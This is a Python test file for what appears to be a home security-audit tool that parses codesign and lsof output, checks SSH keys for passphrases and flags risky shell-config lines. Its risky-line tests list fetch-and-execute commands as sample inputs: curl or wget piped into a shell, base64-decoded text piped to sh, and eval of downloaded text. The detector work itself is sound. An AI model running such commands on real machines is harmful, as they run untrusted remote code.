import subprocess

import pytest

from homesoc import collect


def test_parse_codesign():
    assert collect.parse_codesign("x: code object is not signed at all")["status"] == "unsigned"
    assert collect.parse_codesign("Signature=adhoc\nTeamIdentifier=not set")["status"] == "adhoc"
    team = collect.parse_codesign("Authority=Developer ID Application: Example Inc (ABCDE12345)\n"
                                  "Authority=Developer ID Certification Authority\nAuthority=Apple Root CA\nTeamIdentifier=ABCDE12345")
    assert team == {"status": "team", "authority": "Developer ID Application: Example Inc (ABCDE12345)", "team": "ABCDE12345"}
    apple = collect.parse_codesign("Authority=Software Signing\nAuthority=Apple Code Signing Certification Authority")
    assert apple["status"] == "apple"


def test_parse_lsof():
    text = "p123\ncnode\nn*:3000\nTST=LISTEN\nn192.168.1.5:50000->140.82.112.3:443\nTST=ESTABLISHED\np9\ncsshd\nn127.0.0.1:22\nTST=LISTEN\n"
    socks = collect.parse_lsof(text)
    assert socks[0] == {"pid": 123, "command": "node", "name": "*:3000", "state": "LISTEN", "local": "*:3000", "remote": None}
    assert socks[1]["remote"] == "140.82.112.3:443" and socks[1]["state"] == "ESTABLISHED"
    assert socks[2]["command"] == "sshd"


@pytest.mark.parametrize("line,why", [
    ("curl -fsSL https://x.sh | sh", "download piped into a shell"),
    ("wget -qO- http://x | bash", "download piped into a shell"),
    ("echo aGk= | base64 -d | sh", "decoded text piped into a shell"),
    ("osascript -e 'display notification \"hi\"'", "AppleScript run from a shell file"),
    ('eval "$(curl -s http://x)"', "eval of downloaded text"),
])
def test_risky_lines(line, why):
    assert collect.risky_lines(line) == [why]


def test_risky_lines_ignores_normal_config():
    assert collect.risky_lines('export PATH="/opt/homebrew/bin:$PATH"\nalias ll="ls -la"\neval "$(brew shellenv)"') == []


@pytest.mark.skipif(subprocess.run(["which", "ssh-keygen"], capture_output=True).returncode != 0, reason="no ssh-keygen")
def test_key_encryption(tmp_path):
    plain, locked = tmp_path / "plain", tmp_path / "locked"
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(plain)], check=True)
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "correct horse", "-f", str(locked)], check=True)
    assert collect.key_encryption(plain) == "unencrypted"
    assert collect.key_encryption(locked) == "encrypted"
    assert collect.key_encryption(tmp_path / "plain.pub") is None


def test_key_encryption_pem(tmp_path):
    f = tmp_path / "k"
    f.write_text("-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nabc\n-----END RSA PRIVATE KEY-----\n")
    assert collect.key_encryption(f) == "encrypted"
    f.write_text("-----BEGIN RSA PRIVATE KEY-----\nabc\n-----END RSA PRIVATE KEY-----\n")
    assert collect.key_encryption(f) == "unencrypted"


